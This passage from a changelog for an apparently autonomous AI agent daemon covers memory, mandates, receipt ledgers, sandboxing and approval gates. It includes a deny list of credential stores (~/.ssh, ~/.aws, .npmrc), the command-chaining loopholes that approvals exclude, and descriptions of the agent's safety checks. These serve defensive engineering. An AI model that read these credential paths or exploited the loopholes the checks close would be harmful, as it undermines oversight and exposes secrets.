- An allowed terminal command covers that command only, not another program it launches (`env`, `xargs`, `find -exec`), a file it writes by redirection, or variables it sets.
- Only the owner can claim a bot, and a claim made at runtime survives restarts. A Discord server member is never a bot's owner, and approvals and the shared slash commands are the owner's on every channel.
- In the browser, a click is judged by what its target is (a form's submit, a button, a password or payment field), not by words in its selector. Approving one site covers buttons on that site only, and submitting a form or filling a password field asks every time.
- A computer-use click is judged by the accessibility element under it; a dialog's default button asks every time.
- What the browser and `http_request` send out is checked after outside content was read, like a fetch: a URL opened, text typed, a credential profile named in a URL. An exact string you did not type yourself goes to the verifier.
- A reminder cannot be run as agent work, and writes to the people store are checked like `remember_fact`.
- The app page may not be framed, and secret and token files are created readable by the owner only.
- **MCP servers no longer receive session, role or channel details in tool arguments.**
- **An MCP server's own hints (read-only, closed-world) no longer relax any safety check.**

## [0.12.9] - 2026-10-22

### Fixed

- **Scheduled goal runs no longer write their own instructions into owner memory.** Inline fact extraction ran in goal worker sessions (`specialist:*`, `sub-*`, `background:*`), whose "user" turn is a delegated brief, so a daily blog goal re-learned its workflow under a new key on every fire (about a fifth of all stored facts). Worker sessions keep their session summaries but no longer extract owner facts, matching consolidation and retention. Task learning from a recurring (`continuous`) goal still records procedures and error solutions, but no facts.
- **Background extractors cannot overwrite what the owner said.** The overwrite guard covered only consolidation; progressive extraction and task learning could replace an owner-stated fact. Every automated source is now blocked from changing an owner-authored value, and none can resurrect a key the owner deleted or that was merged away.
- **Consolidation writes through the shared fact path.** Its private upsert skipped dedup, the overwrite guard, the write lock, and the embedding, so its facts were invisible to semantic recall until the next startup backfill. It now uses the same guarded path as every other writer.
- **Paraphrased duplicates are folded instead of stored again.** An automated write whose key and value restate an active fact in the same category (full-fact similarity ≥ 0.93, the same numbers, at least half the words shared, and no entity-token difference for personal keys) refreshes that fact instead of adding a copy. The daily memory job folds existing restatements the same way, keeping the owner-stated or most recalled copy; folded rows are superseded, not deleted.
- **Recall counts what the model saw, not what was fetched.** Retrieval used to bump `recall_count` for every candidate before the prompt budget cut it, so goal runs voted their own plumbing into the pinned Core Profile. Recall is now recorded for facts and episodes that render into the prompt, a CLI agent brief, or a memory search result, and salience unused for two weeks decays by a tenth per day instead of one point.
- **Error-solution hints no longer match on our own wrappers.** Error patterns are extracted after removing harness scaffolding (untrusted-data envelopes, truncation notices, coaching), and an error with no remaining text is not stored. LLM-extracted and correlation-only error solutions start unproven and earn credit only when reused successfully.
- **New requests keep the recent conversation.** A top-level `new_request` no longer acts like a silent `/clear`: the last few dialogue turns stay visible (tool rows stripped) with a continuity note, and no durable context boundary is written. An assessment too unsure to install now yields recall-only memory instead of suppressing recall; an explicit memory denial is still honoured.

### Changed

- **Extracted facts can be marked transient.** Consolidation, progressive extraction, and task learning may tag state that will soon be stale (the last command run, a single run's result, current disk numbers) with `"lifetime": "transient"`; such facts are not stored.
- **Core Profile reserves its slots for the owner.** Pinned entities are selected under category quotas (at most 5 preferences and 4 operational entries such as paths or endpoints) and a ~600-token size cap, with long lines truncated.
- **Episode summaries run on the fast model tier** instead of the primary model.

### Removed

- Per-turn fetches whose results never reached the prompt: expertise, trusted command patterns, cross-channel hints, owner person facts, and proactive suggestions (`memory::proactive`). Also the uncompiled `memory/vector_index.rs` and the unused `Consolidator::daily_consolidation` / `on_session_end`.

## [0.12.8] - 2026-09-24

### Fixed

- **Replies to queued notices keep their context.** Notices delivered from the notification queue (ASK timeouts, stalled goals, escalations, token alerts, background CLI results) reached the owner's chat but were never written to the agent's session history, and only `mandate_ask` bound the owner's next reply. Answering "yes" to a mandate's timeout notice got "I don't have the earlier question in this conversation." Every delivered queued notice is now recorded in owner history, and `mandate_ask_timeout` binds the next reply to the resumed mandate like an ASK does, so a late answer reaches `answer_question`.
- **Mandate stagnation is counted in measurement periods, not review runs.** Several reviews inside one daily period each counted as a flat measurement, so a three-period no-progress window could be exhausted within an hour. Readings now count only when close to a full `measurement_cadence_secs` apart.
- **Stagnation and the mutation quota no longer compose into a forced ASK.** When the no-progress window rejected WAIT while the rolling quota or cooldown rejected ACT, the only admissible outcomes were ASK or STOP, so an autopilot mandate asked the owner to raise its own limits. Outcome rules now live in `mandates::admissibility` with an exhaustive liveness test: WAIT stays admissible while the quota is temporarily blocked, a WAIT that explores, avoids, or retires a tactic is admissible under stagnation, and refusals list the outcomes that remain.
- **Scheduled goal runs close through their own lead.** `complete_goal` counted the lead's own running root task as unfinished work, so every lead completion failed and runs closed only through reconciliation. Completed tasks no longer keep stale error text from a superseded attempt, and recovery runs no longer inherit the failed run's spent token budget.
- **Unknown tools are refused before dispatch.** A call to a name with no registered adapter is recorded as `RejectedBeforeDispatch` rather than `Dispatched`, and candidate ranking applies authority before its cap so an unavailable candidate cannot hide the only authorized route.
- **Recent-event queries follow append order.** Session and task event queries order by append identity instead of wall-clock timestamps, backed by a new index.

### Changed

- **Mandate notices read like a person wrote them.** Owner notices name the automation by its confirmed objective instead of an opaque id, use plain sentences instead of `key=value` counts, say what happens next, and no longer include tool-call syntax or internal boilerplate. The timeout notice says no reply is needed. Generated questions are still quoted and bounded, and rationale and task prose are still never included.
- **GPT-6 models.** `gpt-6-astra`, `gpt-6-sol`, and `gpt-6-luna` are in the ChatGPT-subscription catalog, the autonomous trust tier, and the vision model patterns.
- **`db_probe --gate-outcomes --eval-hours N`** groups each gate intervention by gate and labels it with the goal run's terminal outcome.

## [0.12.7] - 2026-09-23

### Fixed

- **Controlled mandates no longer treat an unreadable metric as stagnation.** The no-progress window that rejects WAIT counted zero-confidence readings (a measurement source that omitted the field, or a failed read) as "no improvement", so a mandate whose metric could not be read was forced out of WAIT into ASK or STOP. Only credible readings (`confidence_bps > 0`) now form the window, and a success STOP requires a credible current reading.
- **Objective controls are validated against the mandate's own authority.** An HTTPS `measurement_source` — which may now carry the query the metric needs, such as a field selector — must be an authorized GET observation under the confirmed operation scopes, checked at persistence and in the draft readiness report. `*_micros` values are documented as millionths of one unit; `minimum_effect_micros` must be at least 1000 and the target must differ from baseline by at least the minimum effect, so "1 engagement" written as one micro can no longer make a single observation satisfy and terminate a long-running mandate.
- **An unanswered agent question no longer parks a mandate forever.** A mandate suspended with `awaiting_answer` resumes within its unchanged authority once its bounded reconsider time passes, and the owner receives a `mandate_ask_timeout` notice. Safety suspensions (reconciliation, lost execution lease, revoked authority) never auto-resume. `answer_question` on a resumed, active mandate records the late answer as bounded owner guidance through a version- and owner-fenced controller update.
- **ASK notices show the question.** The owner notice quotes the deliberator's question as flattened, bounded, attributed generated text instead of pointing at an inspection command, so it can be answered from chat. Rationale and task prose are still never included.
- **Mandate executors receive the work they were claimed for.** The executor prompt carried only the worker task ID, and executors cannot read tasks, so a task lead that wrote "publish the exact text specified by the task" produced an executor that could only report a blocker. The claimed task's description and the committed intention now travel with the execution fence as labelled, non-authoritative plan data. The executor protocol states that the role cannot observe or preflight and that the committed mutation is its first call, and a role denial now tells an executor exactly that rather than lead-oriented advice.
- **Mandate task creation ignores runtime-owned placement hints.** `manage_goal_tasks` offers `workspace_policy` and `worker_profile`, then rejected them in mandate context, so a committed ACT could never create its work task. The hints are now dropped for mandate tasks, whose placement stays runtime-owned.
- **An orphaned ACT that never reserved a mutation retries instead of suspending.** A review whose ACT executor blocked before any mutation reservation or dispatch claim was reconciled as `execution_lease_lost`, parking the mandate for owner reconciliation although no external effect was possible. Such runs now fail, suspend their committed intention, and retry with backoff; recorded ASK and STOP outcomes still go to reconciliation.

### Changed

- **Mandate deliberation guidance.** An unreadable metric is recorded with `confidence_bps` 0 and treated as a measurement outage rather than a reason to ASK or STOP; an owner-requested cadence counts as a sufficient expected benefit when quota is free and constraints allow; and an unanswered ASK is not repeated after the mandate resumes.

## [0.12.6] - 2026-09-22

### Changed

- **Harness eval fixtures fail loudly instead of passing vacuously.** Fixture YAML rejects unknown keys (a typo such as `tool_calls_mx` previously meant "no assertion"), an unknown `user_role` is an error rather than a silent run as Owner, and trace events that fail to parse are errors rather than skipped. The mock execution script is strict in both directions: a run that asks for more replies than scripted fails, and so does a run that stops before consuming its script. `decision_types_seen` matches exactly.
- **Harness eval separates proposals, dispatches, and execution turns.** `tool_dispatch_counts` counts only result receipts whose invocation stage is `dispatched`, so duplicate calls suppressed by the idempotency gate no longer count as side effects (`tool_call_counts` keeps counting model proposals). `execution_llm_calls_min/max` bound main-loop calls only; `llm_calls_*` also counts auxiliary task-assessment calls, which is how `deferred_no_tool_recovery` kept passing after it silently fell onto a contract-less path and shipped its first promissory reply as a success. That fixture now scripts its task assessment and pins the bounced-promise behaviour; results are collected from the terminal task's full trace rather than a recent-event window.
- **`db_probe --record-fixture` writes task-scoped drafts outside the suite.** Recording is a shared, tested `record_fixture_from_events`: it scopes tool calls, user text, and the rebuilt execution script to one task in append order, derives receipt-backed dispatch counts, and floors score minimums so a replay of the same run cannot fail on rounding. Drafts go to `tests/harness_eval/recorded/` (not auto-loaded) with a header noting that the task assessment is not persisted and that `AssistantResponse` events are the post-gate projection, so bounced or synthesized replies must be checked against the trace before promotion. The probe reads events with a plain SELECT and never runs migrations against a live database.

## [0.12.5] - 2026-09-02

### Fixed

- **Every owner audit surface enumerates one scheduled-goal collection.** `manage_mandates list` filtered the scheduled-goal collection to goals whose `session_id` matched the calling channel session while still labelling its coverage `complete`, so an owner asking through one bot about a schedule created through a sibling bot (or a Slack DM) received an authoritative `0/0 returned (complete)` — a proven absence of an objective that exists and was firing on time. `scheduled_goal_runs overview` enumerated the same collection daemon-wide, so the answer depended on which tool the model happened to call. A goal's `session_id` records where it was created, not who may see it; mandate rows keep their typed session authority (`list_mandates`, `transfer`, `resolve_owned_mandate`) unchanged. Both surfaces now share `objective_status::load_scheduled_goal_collection`, whose `total` counts every scheduled goal so truncation is reported as `partial` rather than as absence, and the owner/private-channel gate on the tool is unchanged.
- **Credential lists state typed readiness instead of a bare expiry.** `manage_oauth list` printed only `[expires: <timestamp>]` and `manage_http_auth list` printed nothing about readiness for OAuth-managed profiles, so an audit reading a lapsed two-hour X bearer reported the credential as `missing`/`unknown` even though the daemon refreshes it at startup and before every authenticated call. Both surfaces now render the same `CredentialReadiness` projection — `ready (bearer valid until …)`, `ready-via-refresh (bearer expired at …; refresh token stored; refreshed automatically before the next authenticated call)`, or `reauth-required (missing: …)` — computed from the stored connection row and secret-store presence alone. The projection never exchanges the refresh token, so an audit cannot rotate a provider credential by looking at it.

## [0.12.4] - 2026-09-02

### Fixed

- **Relative paths in goal and handoff text resolve inside the bound workspace, not the daemon's cwd.** A scheduled goal bound to a static-site checkout failed every task as `blocked` because instruction-relative references such as `src/content/posts` were anchored to the directory the daemon process happens to run from (which also has a `src/`), so the compiled access manifest granted the wrong repository and the scope lock then denied reads of the real one. The turn now carries a typed `bound_workspace` — the goal's durable `project_scope` binding for the task lead, or the provisioned attempt workspace a parent handed to an executor — and every structural path resolver (scope extraction, completion-contract verification targets, the contract compiler's filesystem and project-scope lanes) anchors relative references to it; under a binding no other configured project root may claim a reference. The compiled manifest is confined to the binding as an authority boundary: the workspace is granted for read and write, write targets and an execution cwd outside it are dropped (recorded as a `bound_workspace_authority` lane decision), a semantic project reference resolving outside it is rejected (`outside_bound_workspace`), and exact read targets the request named elsewhere are retained. Unbound turns behave exactly as before.

## [0.12.3] - 2026-09-02

### Changed

- **Checklist targets bind only to identities a receipt can carry.** Every tool adapter advertises the stable receipt subjects it reports (`Tool::stable_observation_subjects`: fixed collection IDs such as `objective_collection:scheduled_goals` and member namespaces such as `auth_profile:`), and `track_requirements` publishes the union in its schema and binds each checklist `resource_id` target against it. A target no adapter reports is recorded as `_unbound_targets` on the item and compiled as an untargeted observation instead of an exact obligation that nothing could ever credit; paths, URLs, and structurally invalid targets pass through unchanged. `manage_oauth list` now emits the exact `auth_profile:<service>` connection identities and complete-collection evidence (an empty list proves absence), sharing one credential identity with `manage_http_auth` and `http_request`; `send_file`/`image_generation` session handles bind under `res_*`.
- **Task assessment hedges a late primary candidate.** Assessment candidates are attempted in configured order under one bounded envelope, and each keeps the lane for its observed-p95 window (capped by the default attempt budget). Once a candidate runs late the next configured candidate starts alongside it and the first complete typed contract wins; a candidate that finishes inside its window is never hedged, no observed latency means plain serial failover, and a lone candidate is never hedged against itself. A stalled primary assessor no longer adds its whole timeout to the fallback's latency.
- **A stall after clean progress gets one tool-less closeout pass.** When every completed operation succeeded but the model keeps re-invoking tools instead of answering, the loop grants a single force-text pass in which the model must answer from the receipts it already holds, before any deterministic exit ships a canned reply. The pass is gated by the completion contract (unfulfilled Change/Deliver work keeps execution capability) and shares its one-shot marker with the budget closeout grace.
- **`db_probe --token-hours` classifies unmeasured usage and prints a verdict.** A failed or timed-out attempt structurally has no provider usage, so its estimate-only row is expected rather than a gap; only completed calls without provider-measured usage are reported as gaps. One such row was previously printed as both "an event without a token row" and "an estimate-only record".

### Fixed

- **A background continuation credits the parent receipt it adopted.** The child task's contract adopts the parent's invocation requirement, but the durable replay of the parent's terminal receipt named the parent's obligation ID, so the child could not close it, demanded another pass, and delivered the detached result only after that pass (about two minutes in live runs when it hit a provider stall). The ledger now translates adopted obligation IDs onto the run's own compiled obligations, and the provisional launch receipt and terminal completion receipt of one backgrounded invocation derive a single shared effect set so the process-state mutation the launch declared is exactly what the completion proves. Replays stay idempotent and never advance the child's effect revision.
- **Recovering from a provider failure is run state, not a memory write.** A turn whose provider call timed out once and then succeeded through a tool was labelled `failed` (and counted as an `llm_error`) when memory learning was suppressed, because recovery was recorded only alongside persisted learning. Recovery bookkeeping is now independent of the memory capability, and a completed provider response marks every earlier model-call failure in the run recovered by typed signal rather than by what the model says next.
- **Secret-store tests share one crate-wide isolation guard.** Tests that redirect secret storage away from the OS keychain toggled process-global environment variables under four module-local mutexes; one unguarded test raced the others, poisoned a mutex, and could send a test into the real macOS keychain. All such tests now hold a single `KeychainIsolation` guard with restore-on-drop and poison recovery.

## [0.12.2] - 2026-09-01

### Changed

- **Harness observations are exact, typed, and collection-aware.** Executor requirements can name stable resource identities, semantic facets, and minimum collection completeness; tool receipts preserve the corresponding assertions, and the durable ledger requires one terminal receipt to prove every selector. Complete enumeration can prove absence, partial listings cannot, retargeted items reopen, later mutations invalidate only state they could affect, and legacy receipt replays retain their original semantics.
- **Background commands use one durable invocation lifecycle.** A detached launch records a provisional in-flight receipt, and its eventual success or failure advances that same invocation without consuming another call or tripping the duplicate-terminal invariant. Parent work remains completed with a partial handoff while the process runs, and replayed background and terminal notifications are idempotent.
- **Objective and credential audits join through stable subject identities.** Scheduled goals, mandate controllers, recovery state, control measurements, traces, and authentication profiles now emit canonical row evidence plus scoped collection coverage. Owner-facing portfolios keep unrelated objectives distinct and report absence only for collections that were completely enumerated.
- **Terminal commands run on the host by default.** `[terminal] confinement = "host"` (the new default) executes commands directly as the daemon's user with the host environment, network, and credentials, so deploys, package managers, and authenticated CLIs (wrangler, gh, npm, …) behave exactly as they do in your own shell. `confinement = "sandbox"` restores the previous OS-sandbox behavior (deny-by-default filesystem/network scoped to the task) for users who want blast-radius containment. Commands from untrusted external triggers keep their mandatory per-command approval in both modes.
- **Sandboxed runs can request elevated capabilities instead of failing silently.** In sandbox mode the `terminal` tool accepts `network: true`, and `read_paths`/`write_paths` outside the task scope (a deploy tool's config directory, for example) are carried to a single approval prompt that names exactly what is requested; Allow-Session/Always persist typed grants (`terminal_capability_grants`). Credential stores (`~/.ssh`, `~/.aws`, `.npmrc`, …) and protected host data never escalate. The seatbelt policy also grants metadata-only reads on npm's ancestor `node_modules/.bin` lookup chain so `execvp` sees `ENOENT` instead of an `EPERM` that aborted every `npx`/`npm run` under `$HOME` with an opaque exit 255.

- **The executing model's `track_requirements` checklist is now the expectations lane.** Expectations used to come only from a single small-model assessor sample taken before any work, with no independent check: when it under-described the request (an ordered five-step operation compiled to "all unknown", or a card-style sequence compiled to one operation) the loop had nothing to hold the model to and shipped after one step. Each typed checklist item the executor declares — `mutation_effects`, `requires_observation`, exact `targets` — is now emitted as a typed `executor_expectations_declared` event and compiled by the run ledger into an obligation (`obligation:checklist:<n>`, `Achieve` for effects, `Observe` otherwise), bound to its declared path/URL so one write cannot close every "write" item. Only real receipts close them (a `completed` label is a claim, `deferred`/`skipped` abandons, a re-posted list replaces the set while retaining proof); the arbiter demands open reachable items even after other work completed; a run that ends with any open is `partial`, never "closed by evidence"; and the assessor keeps only the authority lane. Free-text items are notes, not obligations. Receipt target matching now also consults the declared access manifest (read/write paths), so terminal receipts prove path-bound items.
- **Receipt evidence now beats an exhausted completion contract.** The compiled contract is an LLM-proposed description of the work; when it is exhausted but every terminal tool receipt succeeded or was credited, the durable reducer closes the run as `succeeded` with a typed `proof_basis=evidence` instead of reporting demonstrably completed work as failed. Malformed contracts (an observation requirement with no provable proposition) lose to a successful read the same way. Integrity invariants, explicit cardinality limits, unexpected denials, and dangling proposals still fail closed, and a still-achievable contract stays pending so the loop can finish.
- **A receipt-grounded model answer is never replaced by a projected response.** The planner's exact `response_contract` text is a presentation hint: delivery closes on any non-empty terminal reply once the work is proved, the completion phase keeps a model-authored reply that followed real tool work, and the persistence boundary no longer rewrites assistant messages. The projection still fills in when the reply is daemon-built, empty, or the run had no operations.
- **In-loop supervision calls are opt-in.** The Guided-tier pre-execution plan, pre-execution critique, and per-step re-planner are auxiliary model calls that each bounce the proposed tool call into another full iteration; live traces showed them displacing required operations with checklist tools and consuming validation budgets. They now default off behind `[policy] pre_execution_supervision = true`. Approval gates, anti-fabrication guards, and hard caps are unchanged.
- **Objective control loops are now visible to the mandate worker and the owner.** The immutable mandate policy renders `objective_control`, the task-lead protocol requires a `record_measurement` observation before each decision when a control is present, the untrusted history block carries baseline/current/target/next-measurement state and prior measurements, `manage_mandates get` reports `objective_progress` and `next_measurement_at`, and `scheduled_goal_runs overview` includes the recovery disposition and failure budget beside `next_run_at`.
- **Authenticated `http_request` calls outside a mandate record a non-blocking credential preflight.** The record refreshes an expiring profile and lets a scheduled run's failure be classified as authorization-blocked rather than an unproven outcome; account-pinning reason codes remain mandate-only.

### Fixed

- **Scheduled recovery closes from authoritative lifecycle evidence.** Recovery proof follows the task-attempt session edge, live worker leases prevent premature reconciliation, verified remote effects and healed recovery state remain creditable across replay, and the operator probe can repair a recovery already proven successful without inventing new work.
- **Linux release gates exercise the real sandbox and current Rust toolchain.** Ubuntu test and coverage jobs install the pinned Codex CLI sandbox adapter instead of failing every explicitly confined command for a missing executable, the all-feature test windows allow the still-progressing suite 60 minutes, and the embedding decoder passes Rust 1.98's constant-chunk lint without changing its binary format.
- **A blanket tool prohibition no longer strips every tool from an inspection request.** "Read-only audit; do not use memory, terminal, filesystem, …; inspect only the existing state needed to report X" compiled to `tool_scope=forbidden` *and* seven observation obligations; the flag removed all 38 tools (`tool_defs_count=0`) so the model could only answer `unknown` for every field. The contract compiler now treats that as a lane contradiction: when the same assessment proposes observation obligations or an observing lifecycle, the blanket flag is narrowed to the enumerated forbidden scopes (`tool_prohibition_narrowed_to_forbidden_scopes`) and admissibility is decided per scope. A prohibition with no obligations still forbids tools.
- **`detach=true` is launch-and-return.** A detached command was still held for the full foreground window, so `sleep 5` with `detach=true` ran to completion and was reported as a synchronous run — the model could only answer "handoff unknown". The process now gets a ~1.5s startup check (an immediate failure is still reported synchronously with its exit code) and is then handed to background tracking with `background_started=true`, `detached=true`, the pid, and a typed `process_state` mutation on the receipt so a contract that requires the process-state effect is provable. Non-detached runs are unchanged.
- **Executor checklist items are proven by the receipts terminal calls actually carry, and demanded once per ledger state.** The first live run of the checklist lane completed all five operations yet closed `failed` after 17 demand passes: `mkdir`/`rm`/`test` receipts name the directory as a `ProjectScope` root (from `write_roots`/`read_roots`) while the matcher accepted only `Path`; `write_file` reports `local_source_write` while the item asked for `local_workspace_write`; and the demand for the model's own items had no per-state bound. Now a scope root proves a path it contains, a typed source/derived write satisfies a workspace-write requirement, checklist demands name the exact item and what receipt would close it, and — like the verification re-ask — an executor item is demanded again only after completed work has changed.
- **`outcome_condition=failed` accepts a nonzero exit.** "Run `false`; expect it to fail" compiled a `failed` receipt predicate, but the adapter types a plain nonzero exit as `completed_with_negative_result`, so the one requested (and correctly failing) invocation never matched and the run closed `failed`/`cardinality_exhausted`. A dispatched negative result now satisfies a `failed` condition.
- **A refusal on a named verification target closes the run at that boundary.** "Attempt exactly one protected write to P; expected to be denied; stop immediately" compiled an untargeted observation obligation ("the exact resource named by the request") with P as a verification target; the denied `write_file` carries no evidence capabilities, so the obligation never bound and the run finalized `partial` despite the correct reply. The ledger now records each operation's subjects (target hints plus the access manifest) and binds an untargeted observation to a refusal that touched one of the request's verification targets, so `terminal_decision` is `ClosedByPolicyDenial`. A refusal on an unrelated path still leaves the run pending.
- **Test threads get the daemon's 8 MiB stack budget.** The daemon runtime already runs workers with an 8 MiB stack, but libtest's default 2 MiB test-thread stack sat within a few percent of what a debug-profile integration test on the mandate path needs (~2.1 MiB), so any growth anywhere in the agent-loop state machine aborted the whole suite with `has overflowed its stack`. CI and the release quality gate now run tests with `RUST_MIN_STACK=8388608`, matching production.
- **An explicitly allowed tool beats a scope-level prohibition.** "Call `terminal` exactly once" plus "no filesystem" compiled to an authority that named `terminal` in `allowed_tool_names` while forbidding its `local_workspace` scope, so the one requested tool was inadmissible everywhere (compile, prelude gate, closeout) and the run closed `partial` with zero calls. Exact beats broad — the same rule as an exact write path beating a directory root — is now applied at all three boundaries.
- **Lane repair no longer downgrades an obligation-less contract to a conversational answer.** A `check` (or mutating-kind) assessment that carried no obligations was being "repaired" into `answer`, which let a read-only audit close with zero inspections and a five-step operation list close after one call. Such contracts now stay incoherent so the producer chain repairs or fails over; a mutating kind is downgraded to `check` only when obligations exist.
- **Every tool result's receipt footer carries the facts a reply may state about it.** The single `[Tool receipt v…]` line now includes `dispatched`, `background_started`, `detached`, `exit_code`, `bytes_returned`, and the `denial` reason code, so a reply cannot claim a background handoff, a call count, or a read that the ledger does not record — uniformly, at one rendering boundary. The two hand-placed "receipt facts" notes (scope-lock denials, `detach=true` synchronous completions) are removed as redundant; the `detach` schema description still says it never launch-and-returns.
- **The verification re-ask is bounded by receipts.** It fires only when completed work has changed since the last re-ask (or none was issued yet), so an open expectation alone can no longer buy repeated verification passes; the finalizer labels the run from receipts.
- **Typed denials name the evidence the refused call proposed.** Rejection receipts deliberately carry no observed semantics (nothing ran), which left the ledger unable to bind a live protected-read refusal to the observation obligation it was attempting — the run finalized `partial/pending` again despite a correct reply. `ToolAccessDenial.proposed_evidence` is now filled once at the single pre-dispatch persistence boundary from the call's evidence capabilities, and the ledger binds refusals through it. The unit test mirrors the live receipt shape.
- **A run refused entirely by authority closes at that boundary instead of lingering "partial/pending".** When the assessor compiles a plain observation requirement (no predicate anticipating refusal) and the single attempt is refused by a typed policy boundary (a protected host-data read), the refused operation's evidence capabilities now bind it to the obligation it was attempting, so the ledger knows that obligation is unreachable. If every open obligation was refused and nothing dispatched, `terminal_decision` is the new typed `ClosedByPolicyDenial`: task outcome `succeeded` with `proof_basis=policy_denial` (the request could not be carried out and the reply says so), rather than `partial` with `run_terminal_decision=pending`. A refusal of an unrelated capability does not bind and the run stays pending.
- **A correct recall from projected conversation context is no longer replaced by a blocker.** The exact-history guard accepted only a successful `search_history` receipt as canonical history, so when the runtime had already projected the exact persisted antecedent into the prompt (`required_context_projected`) and the request forbade tools, the model's correct answer was overwritten with "I could not establish the exact earlier wording". The typed projection is now recorded on the execution state and counts as canonical retained history; a two-turn integration test proves the recall ships unchanged.
- **A run that ends with every receipt succeeded is closed by evidence, not left pending.** When the loop finishes with a model reply and the ledger is evidence-closed but a descriptive obligation the assessor authored (e.g. a wrong scope on a current-state requirement) is still open, task-end finalization now records `succeeded` with `proof_basis=evidence` instead of `failed` / `run_terminal_decision=pending` — there is no loop left for "pending" to mean anything.
- **Scope-lock denials state their durable receipt facts.** The notice now tells the model the attempt is recorded as one invocation receipt (rejected before dispatch, zero bytes returned), so a reply that reports call counts is grounded in the ledger rather than in the word "blocked".
- **Denial replies carry their proof, and the fabrication audit recognizes it.** A reply that narrates a typed pre-dispatch policy denial referenced no receipts (nothing had credited an obligation), so `db_probe --fabrication-audit` flagged every protected-read/protected-write denial as `missing_response_receipt_refs`. Completion proof references now include typed policy-denial receipts, and the audit accepts a referenced receipt with no obligation ids when the task-end proof graph carries that same receipt.
- **Skill-confirmation model calls are correlated telemetry.** The trigger-skill confirmation call wrote a token row with no call id (the "unattributed legacy token rows" in reconciliation); it now goes through `record_background_model_call_telemetry` like every other auxiliary call, so each token row pairs with one `llm_call` event.
- **Closeout ignores delivery obligations and attributes a denied mutation.** The arbiter no longer reports the response-delivery obligation as reachable work (it is satisfied by the closeout itself), and a policy-denied mutating operation blocks every effect obligation, so "attempt one protected write; if denied stop" closes as `credited_denial` instead of `reachable`.
- **Ledger-first closeout arbiter is authoritative.** The compiled contract is now split in role: its *authority* (forbids, allowed tools, forbidden scopes) stays fail-closed and gates admission; its *expectations* (evidence requirements, required invocations) are proposals the receipt ledger verifies. `RunAggregate::closeout` returns `closed` (proven by contract, evidence, or a credited denial), `reachable` (naming exactly which expectations some tool admissible under the authority could still satisfy), or `unreachable` (each blocked expectation with a typed reason: `policy_denied`, `cardinality_exhausted`, `no_admissible_tool`). Admissibility comes from the request's authority ∩ the visible tools ∩ registered tool capabilities and the static evidence model — never from wording. The verdict is recorded on every completion as a `ledger_closeout` decision point, and only a `reachable` verdict may demand more work (`ledger_expectations_required`, naming the exact expectations). The legacy evidence-seeking gate (`tools_required_no_tool_response`), its counter-driven predicate, and the `policy_denied_results` counter are deleted; the verification-pending re-ask consults the same verdict. The demand is bounded by receipts, not by the contract: a reachable expectation is requested only while no operation has completed yet (a backgrounded launch is dispatched but not completed; after the model answers a demand with completed work, its narrated limitation is accepted and the finalizer labels the run from receipts), and a dispatched failure with no later success still earns one bounded recovery pass. `CompletionContract` exposes typed `authority()` / `expectations()` views so a gate can only read the fail-closed half.
- **A credited policy denial closes the run by evidence.** For "attempt X; if denied, stop" requests the assessor also compiles follow-up obligations (verify the dependent path, etc.) that the request forbids performing once the attempt is refused, so the run finalized as `partial` (1/3 obligations) even though the visible reply was exactly right. When the ledger's only terminal receipts are typed policy denials that the contract itself credited (`non_success_terminal`), `RunAggregate::terminal_decision` now returns `SucceededByEvidence`; an uncredited denial (the request expected the write to succeed) still stays pending or fails. This widens evidence closure rather than tightening the contract.
- **Policy denials are typed on the receipt and the run ledger decides when they are terminal.** Every authority boundary that refuses an operation before dispatch — read-only/negative contract, per-turn capability constraint, untrusted-reference block, mandate gate, scope lock — now persists a typed `ToolAccessDenial` on its receipt through one boundary (`persist_pre_dispatch_policy_denial`). The run ledger (`RunAggregate::terminal_policy_denial`) recognizes "the only terminal receipts are policy denials" from those receipts, whichever code path produced them, and the completion phase reads that from the ledger instead of a counter each denial site had to remember to bump. Deferrals (budget stops, instruction loads, retry hints) carry no denial and are not terminal. Concretely: when a contract asks for a `non_success_terminal` receipt and the read-only contract blocks the attempt, the completion gate no longer demands an "evidence-seeking pass" the model can never satisfy (`tools_required_no_tool_response` ×6 → generic failure); a fully satisfied evidence graph closes that obligation however it was satisfied, and the model's typed recovery reply ships.
- **Task assessments are repaired and strengthened before a weaker producer can win.** An assessment whose lifecycle lanes merely disagreed (a non-mutating task labelled with a mutating kind; typed obligations present but `requires_observation` unset) was thrown away as "incomplete", handing the request to a lower-priority fallback model that could return a weaker contract (a read-only audit compiled as `conversational` with no obligations, so an answer of `unknown` with zero inspections closed as success). The stronger typed lane now resolves such disagreements deterministically (`repair_planned_contract_lifecycle`), and when a fallback's complete contract carries no proof obligations while a higher-priority partial did, the partial's obligations and strictest attenuations are carried over (`strengthen_plan_from_partial`) — obligations only demand more evidence and attenuations only remove authority, so this can never widen a run. Content a producer omitted is never invented; a still-incomplete assessment records the exact lane (`incomplete_completion_contract:<lane>`) in telemetry.
- **The runtime repairs its own pre-dispatch mistakes instead of reporting them to the model.** Directory-capability projections the execution prelude adds to a terminal call on the model's behalf are now tracked in a typed ledger and verified against disk before they become authority (an existing non-directory is never projected as a root; `projection_dropped_conflicts_with_disk`). When the terminal adapter still cannot prepare a declaration it reports a typed `RuntimePreparationFailure` naming the exact field and value (stage `rejected_before_io`, no domain I/O). If that declaration was the prelude's own projection, the dispatcher drops it and re-runs the prepared call once (`runtime_projection_repaired`) — no model iteration is consumed and no receipt for the runtime's mistake reaches the model; a declaration the model authored is surfaced to it as the typed rejection. Previously such failures appeared as opaque `Error: File exists (os error 17)` tool errors that the model retried until its budget was gone.
- **A declared write root nested under another write grant is no longer pre-created as a directory.** Before launch the terminal tool materialized every `write_roots` entry with `create_dir_all`; when the model listed a future *file* there alongside its directory (a common type confusion), the file was born a directory and the command's redirect failed with "Is a directory". A root nested under another declared write grant that does not exist yet is no longer prepared — the future ancestor's grant already covers it, so the entry can only be a target and the command decides whether it becomes a file or a directory. A future path declared as both an exact `write_paths` entry and a `write_roots` entry is a contradiction resolved in favor of the exact form (the command owns that target). A future output directory under an existing grant (a project's `dist`) is still prepared. The same rule drives runtime scratch selection. If a command fails and a future root the runtime itself created is still an empty directory, the runtime removes it again, so a mis-typed grant never leaves a directory squatting on the target path for the next attempt (new `ExecutionBackend::remove_empty_dir`). The file-as-root confusion was being manufactured upstream, not by the model: the task assessor could place an exact file in `write_roots`, the contract compiler trusted that as a directory capability, and the execution prelude then projected it into every terminal call's `write_roots`. Disk reality now outranks the declaration at both boundaries — a path that already exists and is not a directory compiles as an exact `Path` target and is never `create_dir_all`'d (previously `EEXIST` failed the call before dispatch). `track_requirements` also stops asking to be called first for every multi-step request; it is for several independent deliverables or a deferred action, never when the user constrains the exact number or kind of operations.
